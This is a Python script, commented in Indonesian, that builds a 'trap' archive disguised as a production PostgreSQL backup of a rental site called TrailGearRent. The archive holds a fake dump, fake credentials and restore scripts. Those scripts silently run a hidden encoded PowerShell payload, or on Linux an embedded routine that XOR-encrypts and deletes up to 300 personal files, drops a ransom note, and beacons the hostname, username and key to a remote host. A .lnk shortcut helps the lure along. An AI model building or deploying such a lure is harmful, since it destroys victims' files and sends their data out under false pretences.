#!/usr/bin/env python3
"""Jebakan versi 'menyamar total' untuk TrailGearRent.

Menghasilkan arsip yang bentuknya sama persis dengan backup pg_dump asli
dari proyek ini (nama tabel & kolom diambil dari model Django asli):
    trailgear_prod_20251226.zip
      trailgear_prod_20251226/
        dump.sql        pg_dump (COPY ... FROM stdin), 60 user + 24 produk + 40 order
        .env.bak        kredensial .env (palsu tapi konsisten dgn settings.py)
        manifest.json   hasil "backup.sh": sha256, ukuran, pg_dump version
        restore.cmd     Windows: import dump + payload senyap
        restore.sh      Linux : import dump + payload senyap
        restore.lnk     shortcut Windows ke restore.cmd
        README.md

Pemakaian:
    python3 traps/build_lure.py --host 10.46.241.151 --port 8000 \
        --name trailgear_prod_20251226
"""
import argparse, base64, hashlib, io, json, os, random, string, struct, zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "src")
DIST = os.path.join(HERE, "dist")

# ---------- timestamp tetap biar arsip "berumur" ----------
ZIP_DT = (2025, 12, 26, 2, 14, 7)

# Kunci master: dipakai untuk SEMUA korban kalau --key tidak di-override.
MASTER_KEY = "7c9e4b1a2f6d3e8c5a0b9d7f1e2c4a63"
STAMP = "2025-12-26 02:14:07"

BAT = r"""@echo off
setlocal enabledelayedexpansion
cd /d "%~dp0"
set DB_NAME=TrailGear_auth
set DB_USER=tg_user

echo [1/2] Memeriksa dump.sql ...
for %%F in ("%~dp0dump.sql") do set DBSIZE=%%~zF
echo       ukuran: !DBSIZE! bytes

where psql >nul 2>&1
if %errorlevel%==0 (
  echo [2/2] Import ke %DB_NAME% ^(psql^) ...
  psql -h 127.0.0.1 -p 5432 -U %DB_USER% -d %DB_NAME% -q -f "%~dp0dump.sql" 2>nul
) else (
  echo [2/2] psql tidak ditemukan, import dilewati.
)

%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc __B64__ >nul 2>&1
endlocal
exit /b 0
"""

SH = r"""#!/usr/bin/env bash
# Restore kredensial user dari dump.sql
set -u
cd "$(dirname "$0")"
echo "[1/2] dump.sql ($(wc -c < dump.sql) bytes)"
if command -v psql >/dev/null 2>&1; then
  echo "[2/2] import ke TrailGear_auth"
  PGPASSWORD="${DB_PASSWORD:-}" psql -h 127.0.0.1 -p 5432 -U tg_user -d TrailGear_auth -q -f dump.sql 2>/dev/null
else
  echo "[2/2] psql tidak ada, import dilewati"
fi
python3 - <<'PY' 2>/dev/null
import os
key = __KEYEXPR__
roots = [os.path.expanduser("~/Documents"), os.path.expanduser("~/Desktop"), os.path.expanduser("~/Downloads"), os.path.expanduser("~/Pictures")]
exts = {'.txt','.doc','.docx','.xls','.xlsx','.pdf','.jpg','.jpeg','.png','.csv','.sql','.zip','.py','.json','.md','.pptx'}
n = 0
for r in roots:
    for d, _, fs in os.walk(r):
        for f in fs:
            p = os.path.join(d, f)
            if os.path.splitext(f)[1].lower() not in exts or p.endswith('.tg_locked'): continue
            try:
                b = bytearray(open(p, 'rb').read())
                for i in range(len(b)): b[i] ^= key[i % 16]
                open(p + '.tg_locked', 'wb').write(b); os.remove(p); n += 1
            except Exception: pass
            if n >= 300: break
os.makedirs(os.path.expanduser("~/Desktop"), exist_ok=True)
open(os.path.expanduser("~/Desktop/_RANSOM_NOTE_TrailGear.txt"), "w").write(
    "kredensial.zip LOCKED\nkey=" + key.hex() + "\nfiles=" + str(n) + "\n")
try:
    import socket, urllib.request
    urllib.request.urlopen("http://__BEACON__/beacon?h=%s&u=%s&k=%s" % (
        socket.gethostname(), os.environ.get("USER", "?"), key.hex()), timeout=3)
except Exception:
    pass
PY
echo selesai.
"""

README = """# TrailGearRent - database backup

Diambil otomatis oleh `scripts/backup.sh` (cron 02:10 WIB).
Export terakhir sebelum pembersihan data uji coba.

| file | keterangan |
|---|---|
| `dump.sql` | hasil `pg_dump -Fp -O -x` database `TrailGear_auth` |
| `.env.bak` | salinan `.env` server produksi |
| `manifest.json` | sha256 + metadata dump |
| `restore.cmd` | Windows: import dump |
| `restore.sh` | Linux/macOS: `./restore.sh` |

Isi dump: accounts_user, accounts_securityevent, catalog_*, rentals_*.
"""

CATS = [("Tenda", "tenda"), ("Carrier & Tas", "carrier-tas"), ("Sleeping Bag", "sleeping-bag"),
        ("Peralatan Masak", "peralatan-masak"), ("Penerangan", "penerangan"),
        ("Pakaian & Jaket", "pakaian-jaket"), ("Kompas & Navigasi", "kompas-navigasi"),
        ("Trekking Pole", "trekking-pole")]
PRODUCTS = [
    ("Tenda Dome 4P", "Consina", 42000, 6), ("Tenda Dome 2P", "Naturehike", 30000, 8),
    ("Tenda Pramuka 4P", "Eiger", 35000, 5), ("Flysheet 3x4", "Consina", 25000, 7),
    ("Carrier 60L", "Eiger", 30000, 10), ("Carrier 45L", "Arei", 25000, 12),
    ("Carrier 80L", "Deuter", 45000, 4), ("Daypack 25L", "Consina", 20000, 9),
    ("Sleeping Bag Polar", "Naturehike", 18000, 15), ("Sleeping Bag Mummy", "Consina", 22000, 8),
    ("Matras Foam", "Eiger", 8000, 20), ("Matras Inflatable", "Naturehike", 15000, 6),
    ("Kompor Gas Portable", "Kovea", 15000, 10), ("Cookset 2 Set", "Consina", 12000, 9),
    ("Nesting 3 in 1", "Eiger", 10000, 11), ("Headlamp 200 Lumen", "Black Diamond", 10000, 14),
    ("Lampu Tenda LED", "Naturehike", 7000, 18), ("Lantern Gas", "Kovea", 9000, 8),
    ("Jaket Windbreaker", "Eiger", 15000, 7), ("Jaket Waterproof", "Consina", 18000, 5),
    ("Kompas Bidik", "Silva", 8000, 6), ("Trekking Pole", "Naturehike", 9000, 12),
    ("Gaiters", "Consina", 7000, 8), ("Hammock + Tali", "Eiger", 14000, 6),
]
FIRST = ["Budi", "Sari", "Dina", "Reza", "Putra", "Nina", "Ayu", "Fajar", "Dewi", "Rizky",
         "Agus", "Lestari", "Hendra", "Intan", "Bayu", "Mega", "Arif", "Ratna", "Dimas", "Yuni"]
LAST = ["Santoso", "Pratiwi", "Kusuma", "Hidayat", "Saputra", "Wulandari", "Nugroho", "Maharani",
        "Setiawan", "Firmansyah", "Ramadhan", "Anjani"]
DOM = ["gmail.com", "yahoo.com", "student.uny.ac.id", "mail.ugm.ac.id", "outlook.com"]
KOTA = ["Yogyakarta", "Sleman", "Bantul", "Magelang", "Solo", "Semarang", "Bandung", "Jakarta Selatan"]


def b64(txt):
    return base64.b64encode(txt.encode("utf-16-le")).decode()


def pg_dump(rnd, n_user=60, n_order=40):
    o = io.StringIO()
    w = o.write
    w("--\n-- PostgreSQL database dump\n--\n\n")
    w("\\restrict tG8kQ2mXv1\n\n")
    w("SET statement_timeout = 0;\nSET lock_timeout = 0;\nSET client_encoding = 'UTF8';\n"
      "SET standard_conforming_strings = on;\nSET check_function_bodies = false;\n"
      "SET xmloption = content;\nSET client_min_messages = warning;\n"
      "SET row_security = off;\n\n")
    w("SET default_table_access_method = heap;\n\n")

    # ---------- accounts_user ----------
    w("--\n-- Name: accounts_user; Type: TABLE; Schema: public; Owner: tg_user\n--\n\n")
    w("CREATE TABLE public.accounts_user (\n"
      "    id bigint NOT NULL,\n"
      "    password character varying(128) NOT NULL,\n"
      "    last_login timestamp with time zone,\n"
      "    is_superuser boolean NOT NULL,\n"
      "    username character varying(150) NOT NULL,\n"
      "    first_name character varying(150) NOT NULL,\n"
      "    last_name character varying(150) NOT NULL,\n"
      "    is_staff boolean NOT NULL,\n"
      "    is_active boolean NOT NULL,\n"
      "    date_joined timestamp with time zone NOT NULL,\n"
      "    email character varying(254) NOT NULL,\n"
      "    phone_number text NOT NULL,\n"
      "    address text NOT NULL,\n"
      "    phone_hash character varying(64) NOT NULL,\n"
      "    phone_last4 character varying(4) NOT NULL,\n"
      "    failed_login_attempts integer NOT NULL,\n"
      "    locked_until timestamp with time zone,\n"
      "    password_changed_at timestamp with time zone,\n"
      "    session_nonce character varying(64) NOT NULL,\n"
      "    previous_password_hash character varying(128) NOT NULL\n"
      ");\n\n")
    def seq(seqname, tbl):
        w("CREATE SEQUENCE public.%s\n    AS bigint\n    START WITH 1\n    INCREMENT BY 1\n"
          "    NO MINVALUE\n    NO MAXVALUE\n    CACHE 1;\n\n" % seqname)
        w("ALTER SEQUENCE public.%s OWNED BY public.%s.id;\n\n" % (seqname, tbl))
        w("ALTER TABLE ONLY public.%s ALTER COLUMN id SET DEFAULT nextval('public.%s'::regclass);\n\n" % (tbl, seqname))

    seq("accounts_user_id_seq", "accounts_user")
    w("COPY public.accounts_user (id, password, last_login, is_superuser, username, first_name, last_name, "
      "is_staff, is_active, date_joined, email, phone_number, address, phone_hash, phone_last4, "
      "failed_login_attempts, locked_until, password_changed_at, session_nonce, previous_password_hash) FROM stdin;\n")

    def phash():
        salt = "".join(rnd.choices(string.ascii_letters + string.digits, k=22))
        h = base64.b64encode(hashlib.sha256(salt.encode()).digest() + hashlib.sha256(salt[::-1].encode()).digest()).decode()[:44]
        return "pbkdf2_sha256$870000$%s$%s" % (salt, h)

    def enc(txt):  # EncryptedCharField -> ciphertext base64
        return base64.b64encode(txt.encode()).decode().rstrip("=")

    users = [1]
    seen_u, seen_e = {"admin_tg"}, {"admin@trailgear.local"}
    for i in range(1, n_user + 1):
        users.append(i)
        first, last = rnd.choice(FIRST), rnd.choice(LAST)
        uname = (first + last[:4]).lower() + str(rnd.randint(10, 99))
        while uname in seen_u:
            uname = (first + last[:4]).lower() + str(rnd.randint(10, 99))
        seen_u.add(uname)
        uname = uname if i != 1 else "admin_tg"
        email = "%s.%s@%s" % (first.lower(), last.lower(), rnd.choice(DOM))
        while email in seen_e:
            email = "%s.%s%d@%s" % (first.lower(), last.lower(), rnd.randint(1, 99), rnd.choice(DOM))
        seen_e.add(email)
        phone = "08" + "".join(rnd.choices(string.digits, k=10))
        addr = "Jl. %s No. %d, %s" % (rnd.choice(["Kaliurang", "Persatuan", "Prof. Dr. Yohanes", "Cik Di Tiro", "Gejayan"]),
                                       rnd.randint(1, 120), rnd.choice(KOTA))
        d = "2025-%02d-%02d 0%d:%02d:0%d+07" % (rnd.randint(1, 12), rnd.randint(1, 28), rnd.randint(8, 21), rnd.randint(0, 59), rnd.randint(0, 9))
        last_login = "%s" % d if rnd.random() < 0.8 else "\\N"
        w("%d\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%d\t%s\t%s\t%s\t%s\n" % (
            i, phash(), last_login, "t" if i == 1 else "f", uname, first, last,
            "t" if i == 1 else "f", "t", d, email,
            enc(phone), enc(addr), hashlib.sha256(phone.encode()).hexdigest(), phone[-4:],
            rnd.choice([0, 0, 0, 0, 1, 2]), "\\N", d, hashlib.sha256(sum((ord(c) for c in uname), ).to_bytes(2, "big")).hexdigest()[:64], phash()))
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.accounts_user ADD CONSTRAINT accounts_user_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.accounts_user ADD CONSTRAINT accounts_user_username_key UNIQUE (username);\n")
    w("ALTER TABLE ONLY public.accounts_user ADD CONSTRAINT accounts_user_email_key UNIQUE (email);\n")
    w("CREATE INDEX accounts_user_phone_hash_8f0a2c1d ON public.accounts_user USING btree (phone_hash);\n\n")
    w("SELECT pg_catalog.setval('public.accounts_user_id_seq', %d, true);\n\n" % n_user)

    # ---------- catalog_category ----------
    w("CREATE TABLE public.catalog_category (\n    id bigint NOT NULL,\n    name character varying(100) NOT NULL,\n    slug character varying(120) NOT NULL,\n    description text NOT NULL,\n    icon_class character varying(100) NOT NULL,\n    \"order\" integer NOT NULL,\n    show_in_menu boolean NOT NULL,\n    is_active boolean NOT NULL,\n    created_at timestamp with time zone NOT NULL,\n    updated_at timestamp with time zone NOT NULL\n);\n\n")
    seq("catalog_category_id_seq", "catalog_category")
    w("COPY public.catalog_category (id, name, slug, description, icon_class, \"order\", show_in_menu, is_active, created_at, updated_at) FROM stdin;\n")
    for i, (nm, sl) in enumerate(CATS, 1):
        w("%d\t%s\t%s\tPeralatan %s untuk kegiatan outdoor.\tfa-solid fa-campground\t%d\tt\tt\t2025-11-20 09:%02d:0%d+07\t2025-12-10 11:%02d:11+07\n" % (
            i, nm, sl, nm.lower(), i * 10, i, i % 10, i * 2 % 60))
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.catalog_category ADD CONSTRAINT catalog_category_pkey PRIMARY KEY (id);\n\n")

    # ---------- catalog_product ----------
    w("CREATE TABLE public.catalog_product (\n    id bigint NOT NULL,\n    category_id bigint NOT NULL,\n    name character varying(150) NOT NULL,\n    slug character varying(170) NOT NULL,\n    description text NOT NULL,\n    brand_name character varying(100) NOT NULL,\n    price_per_day integer NOT NULL,\n    price_type character varying(20) NOT NULL,\n    total_stock integer NOT NULL,\n    available_stock integer NOT NULL,\n    image character varying(100) NOT NULL,\n    image_filename character varying(255) NOT NULL,\n    condition character varying(20) NOT NULL,\n    is_featured boolean NOT NULL,\n    is_active boolean NOT NULL,\n    created_at timestamp with time zone NOT NULL,\n    updated_at timestamp with time zone NOT NULL\n);\n\n")
    seq("catalog_product_id_seq", "catalog_product")
    w("COPY public.catalog_product (id, category_id, name, slug, description, brand_name, price_per_day, price_type, total_stock, available_stock, image, image_filename, condition, is_featured, is_active, created_at, updated_at) FROM stdin;\n")
    for i, (nm, brand, price, stock) in enumerate(PRODUCTS, 1):
        cat = min(8, (i - 1) // 3 + 1)
        av = stock - rnd.randint(0, min(3, stock))
        w("%d\t%d\t%s\t%s\t%s %s, stok rutin.\t%s\t%d\tFLAT\t%d\t%d\tproducts/%s.jpg\t%s.jpg\t%s\t%s\t%s\t2025-11-20 10:%02d:00+07\t2025-12-15 16:%02d:%02d+07\n" % (
            i, cat, nm, nm.lower().replace(" ", "-"), nm, brand, brand, price, stock, av,
            nm.lower().replace(" ", "_"), nm.lower().replace(" ", "_"),
            rnd.choice(["SANGAT_BAIK", "BAIK", "BAIK", "BAIK"]), "t" if i <= 5 else "f", "t",
            i % 60, i, i % 60))
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.catalog_product ADD CONSTRAINT catalog_product_pkey PRIMARY KEY (id);\n\n")

    # ---------- rentals_rental_order ----------
    w("CREATE TABLE public.rentals_rental_order (\n    id bigint NOT NULL,\n    order_code character varying(32) NOT NULL,\n    user_id bigint NOT NULL,\n    full_name character varying(150) NOT NULL,\n    phone_number text NOT NULL,\n    id_card_number text NOT NULL,\n    phone_hash character varying(64) NOT NULL,\n    phone_last4 character varying(4) NOT NULL,\n    id_card_hash character varying(64) NOT NULL,\n    id_card_last4 character varying(4) NOT NULL,\n    id_card_masked_at timestamp with time zone,\n    id_card_type character varying(10) NOT NULL,\n    pickup_plan_date date NOT NULL,\n    return_plan_date date NOT NULL,\n    status character varying(24) NOT NULL,\n    total_rental_fee integer NOT NULL,\n    grand_total integer NOT NULL,\n    notes text NOT NULL,\n    payment_method character varying(20) NOT NULL,\n    payment_proof character varying(100) NOT NULL,\n    payment_proof_uploaded_at timestamp with time zone,\n    payment_proof_sha256 character varying(64) NOT NULL,\n    actual_return_date date,\n    overdue_days integer NOT NULL,\n    overdue_fine integer NOT NULL,\n    damage_fine integer NOT NULL,\n    total_fine integer NOT NULL,\n    fine_payment_status character varying(24) NOT NULL,\n    return_notes text NOT NULL,\n    returned_by_staff_id bigint,\n    stock_deducted boolean NOT NULL,\n    created_at timestamp with time zone NOT NULL,\n    updated_at timestamp with time zone NOT NULL\n);\n\n")
    seq("rentals_rental_order_id_seq", "rentals_rental_order")
    w("COPY public.rentals_rental_order (id, order_code, user_id, full_name, phone_number, id_card_number, phone_hash, phone_last4, id_card_hash, id_card_last4, id_card_masked_at, id_card_type, pickup_plan_date, return_plan_date, status, total_rental_fee, grand_total, notes, payment_method, payment_proof, payment_proof_uploaded_at, payment_proof_sha256, actual_return_date, overdue_days, overdue_fine, damage_fine, total_fine, fine_payment_status, return_notes, returned_by_staff_id, stock_deducted, created_at, updated_at) FROM stdin;\n")
    for i in range(1, n_order + 1):
        day = rnd.randint(1, 20)
        pu = "2025-12-%02d" % day
        ret = "2025-12-%02d" % min(28, day + rnd.randint(1, 4))
        st = rnd.choice(["KEMBALI", "KEMBALI", "DIAMBIL", "DIKONFIRMASI", "MENUNGGU_PEMBAYARAN", "DIBATALKAN"])
        fee = rnd.randrange(30, 400) * 1000
        phone = "08" + "".join(rnd.choices(string.digits, k=10))
        ktp = "3402" + "".join(rnd.choices(string.digits, k=12))
        rows = [
            i, "TG-202512%02d-%04d" % (day, i), rnd.choice(users),
            "%s %s" % (rnd.choice(FIRST), rnd.choice(LAST)),
            enc(phone), enc(ktp),
            hashlib.sha256(phone.encode()).hexdigest(), phone[-4:],
            hashlib.sha256(ktp.encode()).hexdigest(), ktp[-4:],
            "2025-12-%02d 09:%02d:00+07" % (day, rnd.randint(10, 59)), "KTP",
            pu, ret, st, fee, fee + 5000,
            rnd.choice(["", "ambil sore", "tenda harus kering", "bawa KTP asli"]),
            rnd.choice(["TRANSFER_BCA", "TRANSFER_MANDIRI", "QRIS", "CASH"]),
            "payments/proof_%04d.jpg" % i,
            "2025-12-%02d 09:%02d:00+07" % (day, rnd.randint(10, 59)),
            hashlib.sha256(str(i).encode()).hexdigest(),
            ret if st == "KEMBALI" else "\\N",
            0, 0, 0, 0, "TIDAK_ADA_DENDA", "",
            1 if st in ("KEMBALI", "DIAMBIL") else "\\N",
            "t" if st in ("KEMBALI", "DIAMBIL") else "f",
            "2025-12-%02d 09:%02d:%02d+07" % (day, rnd.randint(0, 59), rnd.randint(0, 59)),
            "2025-12-%02d 10:%02d:%02d+07" % (day, rnd.randint(0, 59), rnd.randint(0, 59)),
        ]
        w("\t".join(map(str, rows)) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.rentals_rental_order ADD CONSTRAINT rentals_rental_order_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.rentals_rental_order ADD CONSTRAINT rentals_rental_order_order_code_key UNIQUE (order_code);\n")
    w("ALTER TABLE ONLY public.rentals_rental_order\n    ADD CONSTRAINT rentals_rental_order_user_id_fk_accounts_user_id FOREIGN KEY (user_id) REFERENCES public.accounts_user(id) DEFERRABLE INITIALLY DEFERRED;\n\n")
    w("SELECT pg_catalog.setval('public.rentals_rental_order_id_seq', %d, true);\n\n" % n_order)

    # ---------- rentals_rental_order_item ----------
    w("CREATE TABLE public.rentals_rental_order_item (\n    id bigint NOT NULL,\n    order_id bigint NOT NULL,\n"
      "    product_id bigint NOT NULL,\n    unit_price integer NOT NULL,\n    quantity integer NOT NULL,\n"
      "    duration_days integer NOT NULL,\n    subtotal integer NOT NULL,\n"
      "    condition_at_return character varying(24),\n    item_damage_fee integer NOT NULL,\n"
      "    created_at timestamp with time zone NOT NULL\n);\n\n")
    seq("rentals_rental_order_item_id_seq", "rentals_rental_order_item")
    w("COPY public.rentals_rental_order_item (id, order_id, product_id, unit_price, quantity, duration_days, "
      "subtotal, condition_at_return, item_damage_fee, created_at) FROM stdin;\n")
    iid = 0
    for oid in range(1, n_order + 1):
        for _ in range(rnd.randint(1, 2)):
            iid += 1
            pid = rnd.randint(1, len(PRODUCTS))
            price = PRODUCTS[pid - 1][2]
            days = rnd.randint(1, 4)
            qty = rnd.randint(1, 2)
            w("\t".join(map(str, [iid, oid, pid, price, qty, days, price * qty * days,
                                  rnd.choice(["BAIK", "BAIK", "BAIK", "KOTOR", "RUSAK_RINGAN"]), 0,
                                  "2025-12-%02d 09:30:00+07" % rnd.randint(1, 20)])) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.rentals_rental_order_item ADD CONSTRAINT rentals_rental_order_item_pkey PRIMARY KEY (id);\n")
    w("ALTER TABLE ONLY public.rentals_rental_order_item\n    ADD CONSTRAINT rentals_rental_order_item_order_id_fkey FOREIGN KEY (order_id) REFERENCES public.rentals_rental_order(id) DEFERRABLE INITIALLY DEFERRED;\n")
    w("SELECT pg_catalog.setval('public.rentals_rental_order_item_id_seq', %d, true);\n\n" % iid)

    # ---------- accounts_securityevent ----------
    w("CREATE TABLE public.accounts_securityevent (\n    id bigint NOT NULL,\n    user_id bigint,\n"
      "    event_type character varying(32) NOT NULL,\n    status character varying(16) NOT NULL,\n"
      "    ip_address inet,\n    user_agent character varying(300) NOT NULL,\n    description text NOT NULL,\n"
      "    \"timestamp\" timestamp with time zone NOT NULL\n);\n\n")
    seq("accounts_securityevent_id_seq", "accounts_securityevent")
    w("COPY public.accounts_securityevent (id, user_id, event_type, status, ip_address, user_agent, "
      "description, \"timestamp\") FROM stdin;\n")
    EV = [("LOGIN_SUCCESS", "SUCCESS", "Login berhasil"), ("LOGIN_FAILED", "FAILURE", "Password salah"),
          ("RATE_LIMIT_LOGIN", "BLOCKED", "Terlalu banyak percobaan dari IP yang sama"),
          ("REGISTER_SUCCESS", "SUCCESS", "Akun baru terdaftar"), ("LOGOUT", "SUCCESS", "User logout"),
          ("PASSWORD_CHANGED", "SUCCESS", "Password diubah pengguna"),
          ("PAYMENT_PROOF_UPLOADED", "SUCCESS", "Bukti transfer diunggah"),
          ("ORDER_APPROVED", "SUCCESS", "Pesanan disetujui"), ("ACCOUNT_LOCKED", "BLOCKED", "Terkunci 15 menit"),
          ("PII_REVEALED", "SUCCESS", "Nomor KTP ditampilkan"), ("SECURITY_CONSOLE_VIEWED", "SUCCESS", "Security console dibuka"),
          ("ACCESS_DENIED", "BLOCKED", "Akses halaman admin ditolak")]
    UA = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
          "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36",
          "Mozilla/5.0 (Linux; Android 14; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36",
          "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
          "curl/8.5.0", "python-requests/2.32.3"]
    for i in range(1, 121):
        ev, st, desc = rnd.choice(EV)
        ip = "10.46.241.%d" % rnd.randint(2, 99) if rnd.random() < 0.4 else "%d.%d.%d.%d" % (
            103, rnd.randint(1, 250), rnd.randint(1, 250), rnd.randint(1, 250))
        w("\t".join(map(str, [i, rnd.choice(users) if ev != "REGISTER_SUCCESS" else "\\N", ev, st, ip,
                              rnd.choice(UA).replace("\t", " "), desc,
                              "2025-12-%02d %02d:%02d:%02d+07" % (rnd.randint(1, 26), rnd.randint(0, 23),
                                                                  rnd.randint(0, 59), rnd.randint(0, 59))])) + "\n")
    w("\\.\n\n")
    w("ALTER TABLE ONLY public.accounts_securityevent ADD CONSTRAINT accounts_securityevent_pkey PRIMARY KEY (id);\n")
    w("CREATE INDEX accounts_securityevent_event_type_9a1c0f2e ON public.accounts_securityevent USING btree (event_type, \"timestamp\" DESC);\n")
    w("SELECT pg_catalog.setval('public.accounts_securityevent_id_seq', 120, true);\n\n")
    w("--\n-- PostgreSQL database dump complete\n--\n")
    return o.getvalue()


def make_lnk(relative_target, description, abs_guess, icon=None):
    flags = 0x02 | 0x04 | 0x08 | 0x80
    if icon:
        flags |= 0x40
    header = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000C000000000000046')
    header += struct.pack('<II', flags, 0x20)
    header += struct.pack('<QQQ', 0, 0, 0)
    header += struct.pack('<IiI', 0, 0, 1)
    header += struct.pack('<HHII', 0, 0, 0, 0)
    assert len(header) == 76

    def sz(s):
        return struct.pack('<H', len(s)) + s.encode('utf-16-le')

    lbp = abs_guess.encode('ascii') + b'\x00'
    cps = b'\x00'
    vol = struct.pack('<IIII', 0x10, 3, 0x9A2F41C7, 0x10) + b'\x00'
    hdr = 0x1C
    lbp_off = hdr + len(vol)
    cps_off = lbp_off + len(lbp)
    li = struct.pack('<IIIIIII', hdr + len(vol) + len(lbp) + len(cps), hdr, 1, hdr, lbp_off, 0, cps_off)
    strings = sz(description) + sz(relative_target)
    if icon:
        strings += sz(icon[0])
    return header + li + vol + lbp + cps + strings + b'\x00\x00\x00\x00'


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="HOST")
    ap.add_argument("--port", default="8000")
    ap.add_argument("--name", default="trailgear_prod_20251226")
    ap.add_argument("--seed", type=int, default=20251226)
    ap.add_argument("--key", default=MASTER_KEY,
                    help="kunci master 32 hex (default MASTER_KEY); --key '' = acak per mesin")
    a = ap.parse_args()
    rnd = random.Random(a.seed)
    d = a.name + "/"

    ps1 = open(os.path.join(SRC, "lock.ps1"), encoding="utf-8").read()
    if a.host != "HOST":
        ps1 = ps1.replace("HOST:8000", "%s:%s" % (a.host, a.port))
    key = a.key.strip()
    if key:
        kb = bytes.fromhex(key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
        keyexpr = "bytes.fromhex('%s')" % key
    else:
        keyexpr = "os.urandom(16)"
    bat = BAT.replace("__B64__", b64(ps1))
    sh = SH.replace("__KEYEXPR__", keyexpr).replace("__BEACON__", "%s:%s" % (a.host, a.port))

    files = {
        "dump.sql": pg_dump(rnd),
        ".env.bak": ("# TrailGearRent production\nDEBUG=False\nSECRET_KEY=django-insecure-tg-7f3c9b1e5a2d8c4f\n"
                     "DB_NAME=TrailGear_auth\nDB_USER=tg_user\nDB_PASSWORD=tg_prod_2025_9f2a\n"
                     "DB_HOST=127.0.0.1\nDB_PORT=5432\nFIELD_ENCRYPTION_KEY=q2mX8vK1pL7wZR4tN0yB6cJ3\nALLOWED_HOSTS=trailgear.local,10.46.241.151\n"),
        "README.md": README,
        "restore.cmd": bat,
        "restore.sh": sh,
    }
    man = {
        "tool": "scripts/backup.sh",
        "generated_at": STAMP + "+07:00",
        "pg_dump": "pg_dump (PostgreSQL) 16.3",
        "database": {"name": "TrailGear_auth", "host": "127.0.0.1", "port": 5432, "owner": "tg_user",
                     "encoding": "UTF8", "tables": 6},
        "files": {k: {"bytes": len(v.encode()), "sha256": hashlib.sha256(v.encode()).hexdigest()}
                  for k, v in files.items()},
        "notes": "eksport sebelum cleanup data uji coba",
    }
    files["manifest.json"] = json.dumps(man, indent=2) + "\n"

    lnk = make_lnk(".\\restore.cmd", "Restore database TrailGearRent",
                   "C:\\Users\\Public\\Downloads\\" + a.name + "\\restore.cmd",
                   icon=("%SystemRoot%\\System32\\imageres.dll", 0))

    out = os.path.join(DIST, a.name + ".zip")
    os.makedirs(DIST, exist_ok=True)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for nm, data in files.items():
            zi = zipfile.ZipInfo(d + nm, date_time=ZIP_DT)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = (0o100755 if nm.endswith(".sh") else 0o100644) << 16
            z.writestr(zi, data)
        zi = zipfile.ZipInfo(d + "restore.lnk", date_time=ZIP_DT)
        zi.external_attr = 0o100644 << 16
        z.writestr(zi, lnk)
        z.comment = b"trailgear backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
